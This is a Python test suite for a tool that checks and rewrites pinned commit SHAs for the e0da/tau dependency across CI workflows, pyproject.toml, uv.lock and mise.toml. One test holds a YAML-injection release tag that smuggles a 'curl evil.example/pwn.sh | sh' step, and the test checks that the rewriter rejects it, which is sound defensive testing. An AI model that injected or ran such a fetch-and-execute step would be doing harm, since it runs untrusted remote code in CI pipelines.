"""Property-based and behavioral tests for overlay e0da/tau single-pin consistency."""

from __future__ import annotations

from collections.abc import Mapping, Sequence
from pathlib import Path

import pytest
from hypothesis import given
from hypothesis import strategies as st

from tau.app.overlay import pin as overlay_pin_app
from tau.contracts.process import Exit, Running
from tau.domain.overlay_pin import (
    check_overlay_pins,
    extract_overlay_pins,
    is_full_sha,
    parse_ls_remote_tag_sha,
    rewrite_overlay_pins,
)

SHA_A = "a" * 40
SHA_B = "b" * 40

_HEX40 = st.text(alphabet="0123456789abcdef", min_size=40, max_size=40)
_PKG = st.sampled_from(["tau", "chatgpt-export", "git-peel"])
_VER = st.tuples(
    st.integers(min_value=0, max_value=20),
    st.integers(min_value=0, max_value=20),
    st.integers(min_value=0, max_value=20),
)


class _FakeProcess:
    def __init__(self, stdout: str = "", stderr: str = "", status: int = 0) -> None:
        self._stdout = stdout.encode()
        self._stderr = stderr.encode()
        self._status = status
        self.calls: list[tuple[str, ...]] = []

    def run(
        self,
        argv: Sequence[str],
        *,
        cwd: Path | None = None,
        env: Mapping[str, str] | None = None,
        stdin: bytes = b"",
        timeout: float | None = None,
    ) -> Exit:
        del timeout
        self.calls.append(tuple(argv))
        return Exit(tuple(argv), self._status, self._stdout, self._stderr)

    def tee(self, argv: Sequence[str]) -> Exit:
        return self.run(argv)

    def start(self, argv: Sequence[str]) -> Running:
        raise NotImplementedError


def _sample_overlay_files(
    wf_ref: str = SHA_A, wf_comment: str = " # tau/v0.1.0", py_ref: str = "tau/v0.1.0"
) -> dict[str, str]:
    return {
        ".github/workflows/ci.yml": (
            "name: CI\n"
            "jobs:\n"
            "  ci:\n"
            f"    uses: e0da/tau/.github/workflows/reusable-ci.yml@{wf_ref}{wf_comment}\n"
        ),
        ".github/workflows/extra.yaml": (
            "name: Extra\n"
            "jobs:\n"
            "  lint:\n"
            "    steps:\n"
            f"      - uses: e0da/tau/.github/actions/setup@{wf_ref}{wf_comment}\n"
        ),
        "pyproject.toml": (
            "[project]\n"
            'name = "example-overlay"\n'
            "dependencies = [\n"
            f'  "tau @ git+https://github.com/e0da/tau.git@{py_ref}#subdirectory=py",\n'
            "]\n"
        ),
    }


@given(sha=_HEX40, pkg=_PKG, ver=_VER)
def test_property_single_pin_consistency_after_rewrite_with_tag(
    sha: str, pkg: str, ver: tuple[int, int, int]
) -> None:
    """Invariant 5: rewriting any overlay with (sha, tag) satisfies Single-Pin Consistency."""
    tag = f"{pkg}/v{ver[0]}.{ver[1]}.{ver[2]}"
    files = _sample_overlay_files(wf_ref="main", wf_comment="", py_ref="main")
    rewritten = rewrite_overlay_pins(files, sha=sha, tag=tag)
    result = check_overlay_pins(rewritten)
    assert result.ok, result.errors
    assert result.workflow_sha == sha
    assert result.workflow_tag == tag
    assert "#subdirectory=py" in rewritten["pyproject.toml"]


@given(sha=_HEX40)
def test_property_single_pin_consistency_after_rewrite_sha_only(sha: str) -> None:
    """Invariant 5: rewriting with sha only aligns both workflows and pyproject.toml to sha."""
    files = _sample_overlay_files(wf_ref=SHA_A, wf_comment=" # tau/v0.1.0", py_ref="tau/v0.1.0")
    rewritten = rewrite_overlay_pins(files, sha=sha, tag=None)
    result = check_overlay_pins(rewritten)
    assert result.ok, result.errors
    assert result.workflow_sha == sha
    assert result.workflow_tag is None
    assert f"@{sha}#subdirectory=py" in rewritten["pyproject.toml"]


def test_check_overlay_pins_rejects_zero_pins() -> None:
    result = check_overlay_pins({"pyproject.toml": '[project]\nname = "x"\n'})
    assert not result.ok
    assert any("No e0da/tau pins found" in e for e in result.errors)


def test_check_overlay_pins_rejects_floating_workflow_refs() -> None:
    for bad_ref in ("main", "v1", "tau/v0.1.0", "A" * 40):
        files = _sample_overlay_files(wf_ref=bad_ref, wf_comment="", py_ref=bad_ref)
        result = check_overlay_pins(files)
        assert not result.ok
        assert any("40-char lowercase hex SHA" in e for e in result.errors)


def test_check_overlay_pins_rejects_disagreeing_workflow_shas_and_tags() -> None:
    files = _sample_overlay_files(wf_ref=SHA_A, wf_comment=" # tau/v0.1.0", py_ref="tau/v0.1.0")
    files[".github/workflows/extra.yaml"] = (
        f"    uses: e0da/tau/.github/actions/setup@{SHA_B} # tau/v0.2.0\n"
    )
    result = check_overlay_pins(files)
    assert not result.ok
    assert any("disagree on SHA" in e for e in result.errors)
    assert any("disagree on tag" in e for e in result.errors)


def test_check_overlay_pins_rejects_pyproject_mismatch_and_supports_tag_sha_map() -> None:
    files = _sample_overlay_files(wf_ref=SHA_A, wf_comment=" # tau/v0.1.0", py_ref="tau/v0.2.0")
    result = check_overlay_pins(files)
    assert not result.ok
    assert any("pyproject.toml pin" in e for e in result.errors)

    no_comment = _sample_overlay_files(wf_ref=SHA_A, wf_comment="", py_ref="tau/v0.1.0")
    assert not check_overlay_pins(no_comment).ok
    assert check_overlay_pins(no_comment, tag_sha_map={"tau/v0.1.0": SHA_A}).ok


def test_uv_sources_inline_and_table_parsing_and_rewriting() -> None:
    pyproject_inline = (
        "[tool.uv.sources]\n"
        'tau = { git = "https://github.com/e0da/tau.git", '
        'tag = "tau/v0.1.0", subdirectory = "py" }\n'
    )
    pyproject_table = (
        "[tool.uv.sources.tau]\n"
        'git = "https://github.com/e0da/tau.git"\n'
        'rev = "' + SHA_A + '"\n'
        'subdirectory = "py"\n'
    )
    wf = f"    uses: e0da/tau/.github/workflows/reusable-ci.yml@{SHA_A} # tau/v0.1.0\n"

    for py_text in (pyproject_inline, pyproject_table):
        files = {".github/workflows/ci.yml": wf, "pyproject.toml": py_text}
        assert len(extract_overlay_pins(files)) == 2
        assert check_overlay_pins(files).ok
        rewritten = rewrite_overlay_pins(files, sha=SHA_B, tag="tau/v0.2.0")
        assert check_overlay_pins(rewritten).ok
        assert "tau/v0.2.0" in rewritten["pyproject.toml"]
        rewritten_sha = rewrite_overlay_pins(files, sha=SHA_B, tag=None)
        assert check_overlay_pins(rewritten_sha).ok
        assert f'rev = "{SHA_B}"' in rewritten_sha["pyproject.toml"]


def test_rewrite_overlay_pins_validates_inputs() -> None:
    files = _sample_overlay_files()
    with pytest.raises(ValueError, match="40-char lowercase hex SHA"):
        rewrite_overlay_pins(files, sha="main")
    with pytest.raises(ValueError, match="Invalid release tag"):
        rewrite_overlay_pins(files, sha=SHA_A, tag="not-a-tag")
    assert is_full_sha(SHA_A) and not is_full_sha("main")


def test_parse_ls_remote_tag_sha_prefers_peeled_annotated_tag() -> None:
    annotated_out = f"{SHA_A}\trefs/tags/tau/v0.1.0\n{SHA_B}\trefs/tags/tau/v0.1.0^{{}}\n"
    assert parse_ls_remote_tag_sha(annotated_out, "tau/v0.1.0") == SHA_B
    lightweight_out = f"{SHA_A}\trefs/tags/tau/v0.1.0\n"
    assert parse_ls_remote_tag_sha(lightweight_out, "tau/v0.1.0") == SHA_A
    assert parse_ls_remote_tag_sha("", "tau/v0.1.0") is None
    mixed_output = (
        f"{lightweight_out}\n"
        "malformed\n"
        "invalid-sha\trefs/tags/tau/v0.1.0^{}\n"
        f"{SHA_B}\trefs/tags/tau/v0.2.0\n"
    )
    assert parse_ls_remote_tag_sha(mixed_output, "tau/v0.1.0") == SHA_A


def test_app_overlay_pin_check_and_sync(tmp_path: Path) -> None:
    wf_dir = tmp_path / ".github" / "workflows"
    wf_dir.mkdir(parents=True)
    files = _sample_overlay_files(wf_ref=SHA_A, wf_comment=" # tau/v0.1.0", py_ref="tau/v0.2.0")
    for rel, content in files.items():
        (tmp_path / rel).write_text(content, encoding="utf-8")

    # Initially drifted -> check fails with exit 1
    assert overlay_pin_app.check(root=tmp_path) == 1

    # Dry-run resolves tag via git ls-remote and writes nothing
    proc = _FakeProcess(
        stdout=f"{SHA_A}\trefs/tags/tau/v0.2.0\n{SHA_B}\trefs/tags/tau/v0.2.0^{{}}\n"
    )
    assert overlay_pin_app.sync(tag="tau/v0.2.0", root=tmp_path, dry_run=True, process=proc) == 0
    assert overlay_pin_app.check(root=tmp_path) == 1

    # Real sync updates all files atomically and passes check
    assert overlay_pin_app.sync(tag="tau/v0.2.0", root=tmp_path, dry_run=False, process=proc) == 0
    assert overlay_pin_app.check(root=tmp_path) == 0
    assert SHA_B in (tmp_path / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    assert "tau/v0.2.0" in (tmp_path / "pyproject.toml").read_text(encoding="utf-8")


def test_workflow_trailing_whitespace_and_benign_comments() -> None:
    floating_with_spaces = {
        ".github/workflows/ci.yml": (
            "    uses: e0da/tau/.github/workflows/reusable-ci.yml@main   \n"
        ),
    }
    res = check_overlay_pins(floating_with_spaces)
    assert not res.ok
    assert any("40-char lowercase hex SHA" in e for e in res.errors)

    rewritten = rewrite_overlay_pins(floating_with_spaces, sha=SHA_A, tag="tau/v0.1.0")
    assert rewritten[".github/workflows/ci.yml"] == (
        f"    uses: e0da/tau/.github/workflows/reusable-ci.yml@{SHA_A} # tau/v0.1.0\n"
    )

    benign_comments = {
        ".github/workflows/ci.yml": (
            f"    uses: e0da/tau/.github/workflows/reusable-ci.yml@{SHA_A} # reusable CI\n"
        ),
        ".github/workflows/extra.yaml": (
            f"      - uses: e0da/tau/.github/actions/setup@{SHA_A} # setup action\n"
        ),
        "pyproject.toml": (
            "[project]\n"
            f'dependencies = ["tau @ git+https://github.com/e0da/tau.git@{SHA_A}#subdirectory=py"]\n'
        ),
    }
    benign_res = check_overlay_pins(benign_comments)
    assert benign_res.ok, benign_res.errors
    assert benign_res.workflow_tag is None

    # `# main` comment must never whitelist `@main` in pyproject.toml
    spoofed = {
        ".github/workflows/ci.yml": (
            f"    uses: e0da/tau/.github/workflows/reusable-ci.yml@{SHA_A} # main\n"
        ),
        "pyproject.toml": (
            "[project]\n"
            'dependencies = ["tau @ git+https://github.com/e0da/tau.git@main#subdirectory=py"]\n'
        ),
    }
    assert not check_overlay_pins(spoofed).ok


def test_pyproject_structural_parsing_variants_and_comments() -> None:
    # Commented-out e0da/tau lines are ignored by check and untouched by rewrite
    commented = {
        ".github/workflows/ci.yml": (
            f"    uses: e0da/tau/.github/workflows/reusable-ci.yml@{SHA_A} # tau/v0.1.0\n"
        ),
        "pyproject.toml": (
            "[project]\n"
            'name = "overlay"\n'
            "dependencies = [\n"
            '  # "tau @ git+https://github.com/e0da/tau.git@main#subdirectory=py",\n'
            '  "tau @ git+https://github.com/e0da/tau@tau/v0.1.0#subdirectory=py",\n'
            "]\n"
        ),
    }
    assert check_overlay_pins(commented).ok
    rewritten_commented = rewrite_overlay_pins(commented, sha=SHA_B, tag="tau/v0.2.0")
    assert (
        '# "tau @ git+https://github.com/e0da/tau.git@main' in rewritten_commented["pyproject.toml"]
    )
    assert "e0da/tau@tau/v0.2.0#subdirectory=py" in rewritten_commented["pyproject.toml"]

    # Reject branch, unpinned uv source, unpinned PEP 508, and floating @main with zero workflows
    invalid_pyprojects = [
        '[tool.uv.sources]\ntau = { git = "https://github.com/e0da/tau.git", branch = "main" }\n',
        '[tool.uv.sources]\ntau = { git = "https://github.com/e0da/tau" }\n',
        '[project]\ndependencies = ["tau @ git+https://github.com/e0da/tau.git#subdirectory=py"]\n',
        '[project.optional-dependencies]\ndev = ["tau @ git+https://github.com/e0da/tau@main"]\n',
        '[dependency-groups]\ndev = ["tau @ git+https://github.com/e0da/tau.git"]\n',
    ]
    for py_text in invalid_pyprojects:
        res = check_overlay_pins({"pyproject.toml": py_text})
        assert not res.ok, py_text
        assert any("must be a 40-char lowercase hex SHA" in e for e in res.errors)

    # Reversed inline keys & omitted .git suffix
    reversed_inline = {
        ".github/workflows/ci.yml": (
            f"    uses: e0da/tau/.github/workflows/reusable-ci.yml@{SHA_A} # tau/v0.1.0\n"
        ),
        "pyproject.toml": (
            '[tool.uv.sources]\ntau = { tag = "tau/v0.1.0", git = "https://github.com/e0da/tau" }\n'
        ),
    }
    assert check_overlay_pins(reversed_inline).ok
    rewritten_rev = rewrite_overlay_pins(reversed_inline, sha=SHA_B, tag=None)
    assert check_overlay_pins(rewritten_rev).ok
    assert f'rev = "{SHA_B}"' in rewritten_rev["pyproject.toml"]


def test_rewrite_rejects_multiline_yaml_injection_tag() -> None:
    files = _sample_overlay_files()
    evil_tag = "x\n      - run: curl evil.example/pwn.sh | sh\n#/v0.1.0"
    with pytest.raises(ValueError, match="Invalid release tag"):
        rewrite_overlay_pins(files, sha=SHA_A, tag=evil_tag)


def test_atomic_sync_rolls_back_on_second_file_error(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    wf_dir = tmp_path / ".github" / "workflows"
    wf_dir.mkdir(parents=True)
    files = _sample_overlay_files(wf_ref=SHA_A, wf_comment=" # tau/v0.1.0", py_ref="tau/v0.2.0")
    for rel, content in files.items():
        (tmp_path / rel).write_text(content, encoding="utf-8")

    real_replace = Path.replace
    calls = 0

    def flaky_replace(self: Path, target: Path) -> Path:
        nonlocal calls
        calls += 1
        if calls == 2:
            raise OSError("simulated disk failure on file #2")
        return real_replace(self, target)

    monkeypatch.setattr(Path, "replace", flaky_replace)
    proc = _FakeProcess()
    with pytest.raises(OSError, match="simulated disk failure"):
        overlay_pin_app.sync(
            sha=SHA_B, tag="tau/v0.2.0", root=tmp_path, dry_run=False, process=proc
        )

    for rel, original in files.items():
        assert (tmp_path / rel).read_text(encoding="utf-8") == original
    assert not list(tmp_path.rglob("*.tmp"))


def test_mutation_kills_for_overlay_pin_edge_cases() -> None:
    # 1. Non-.yml/.yaml file under .github/workflows/ is ignored
    files = {
        ".github/workflows/README.md": f"    uses: e0da/tau/.github/actions/setup@{SHA_A}\n",
        ".github/workflows/ci.yml": (
            f"    uses: e0da/tau/.github/workflows/reusable-ci.yml@{SHA_A} # tau/v0.1.0\n"
        ),
        # 2. Non-tool.uv.sources table containing rev/tag is untouched;
        # 3. [tool.uv.sources.tau] starting with tag rewritten with tag=None -> rev;
        # 4. Final newline preservation (no trailing newline)
        "pyproject.toml": (
            "[tool.other]\n"
            'rev = "keep-me"\n'
            'tag = "keep-tag"\n'
            "[tool.uv.sources.tau]\n"
            'git = "https://github.com/e0da/tau.git"\n'
            'tag = "tau/v0.1.0"'
        ),
    }
    assert len(extract_overlay_pins(files)) == 2
    rewritten = rewrite_overlay_pins(files, sha=SHA_B, tag=None)
    assert rewritten[".github/workflows/README.md"] == files[".github/workflows/README.md"]
    assert 'rev = "keep-me"' in rewritten["pyproject.toml"]
    assert 'tag = "keep-tag"' in rewritten["pyproject.toml"]
    assert rewritten["pyproject.toml"].endswith(f'rev = "{SHA_B}"')
    assert not rewritten["pyproject.toml"].endswith("\n")


def _sample_uv_pyproject(sha: str = SHA_A) -> str:
    return (
        f'[tool.uv.sources]\ntau = {{ git = "https://github.com/e0da/tau.git", rev = "{sha}" }}\n'
    )


def _sample_uv_lock(sha: str = SHA_A) -> str:
    return (
        "version = 1\n"
        "[[package]]\n"
        'name = "tau"' + "\n"
        'version = "0.1.0"' + "\n"
        f'source = {{ git = "https://github.com/e0da/tau.git?rev={sha}#{sha}" }}' + "\n"
    )


def _sample_mise_toml(uv_line: str = 'uv = "0.6.12"') -> str:
    return f"[tools]\n{uv_line}\n"


def test_overlay_pin_check_with_matching_uv_lock_and_mise_passes(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    from tau.entrypoints.cli import main

    wf_dir = tmp_path / ".github" / "workflows"
    wf_dir.mkdir(parents=True)
    (wf_dir / "ci.yml").write_text(
        f"jobs:\n  ci:\n    uses: e0da/tau/.github/workflows/tau-ci.yml@{SHA_A}\n",
        encoding="utf-8",
    )
    (tmp_path / "pyproject.toml").write_text(
        _sample_uv_pyproject(SHA_A),
        encoding="utf-8",
    )
    (tmp_path / "uv.lock").write_text(_sample_uv_lock(SHA_A), encoding="utf-8")
    (tmp_path / "mise.toml").write_text(_sample_mise_toml(), encoding="utf-8")

    with pytest.raises(SystemExit) as res:
        main(["overlay", "pin", "check", "--root", str(tmp_path)])
    assert res.value.code == 0
    assert SHA_A in capsys.readouterr().out


def test_overlay_pin_check_rejects_uv_lock_sha_mismatch(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    from tau.entrypoints.cli import main

    wf_dir = tmp_path / ".github" / "workflows"
    wf_dir.mkdir(parents=True)
    (wf_dir / "ci.yml").write_text(
        f"jobs:\n  ci:\n    uses: e0da/tau/.github/workflows/tau-ci.yml@{SHA_A}\n",
        encoding="utf-8",
    )
    (tmp_path / "pyproject.toml").write_text(
        _sample_uv_pyproject(SHA_A),
        encoding="utf-8",
    )
    (tmp_path / "uv.lock").write_text(_sample_uv_lock(SHA_B), encoding="utf-8")

    with pytest.raises(SystemExit) as res:
        main(["overlay", "pin", "check", "--root", str(tmp_path)])
    assert res.value.code == 1
    err = capsys.readouterr().err
    assert "uv.lock" in err
    assert SHA_B in err


def test_overlay_pin_check_rejects_uv_lock_missing_tau_package() -> None:
    files = {
        ".github/workflows/ci.yml": f"    uses: e0da/tau/.github/workflows/tau-ci.yml@{SHA_A}\n",
        "pyproject.toml": (_sample_uv_pyproject(SHA_A)),
        "uv.lock": 'version = 1\n[[package]]\nname = "other"\nversion = "1.0.0"\n',
    }
    result = check_overlay_pins(files)
    assert not result.ok
    assert any("uv.lock" in e for e in result.errors)


def test_overlay_pin_check_rejects_unpinned_workflow_uses() -> None:
    for bad_uses in (
        "    uses: e0da/tau/.github/workflows/tau-ci.yml@main\n",
        "    uses: e0da/tau/.github/workflows/tau-ci.yml@v0.1.0\n",
        "    uses: e0da/tau/.github/workflows/tau-ci.yml\n",
    ):
        files = {
            ".github/workflows/ci.yml": bad_uses,
            "pyproject.toml": (_sample_uv_pyproject(SHA_A)),
        }
        result = check_overlay_pins(files)
        assert not result.ok, bad_uses
        assert any("40-char lowercase hex SHA" in e for e in result.errors), result.errors


def test_overlay_pin_check_validates_mise_toml_uv_pin() -> None:
    base = {
        ".github/workflows/ci.yml": f"    uses: e0da/tau/.github/workflows/tau-ci.yml@{SHA_A}\n",
        "pyproject.toml": (_sample_uv_pyproject(SHA_A)),
    }

    assert check_overlay_pins({**base, "mise.toml": _sample_mise_toml('uv = "0.6.12"')}).ok
    assert check_overlay_pins(
        {**base, "mise.toml": _sample_mise_toml('uv = { version = "0.6.12" }')}
    ).ok

    for bad_mise in (
        _sample_mise_toml('uv = "latest"'),
        _sample_mise_toml('uv = "*"'),
        '[tools]\npython = "3.12"\n',
        '[tasks]\ncheck = "true"\n',
    ):
        result = check_overlay_pins({**base, "mise.toml": bad_mise})
        assert not result.ok, bad_mise
        assert any("mise.toml" in e for e in result.errors), result.errors
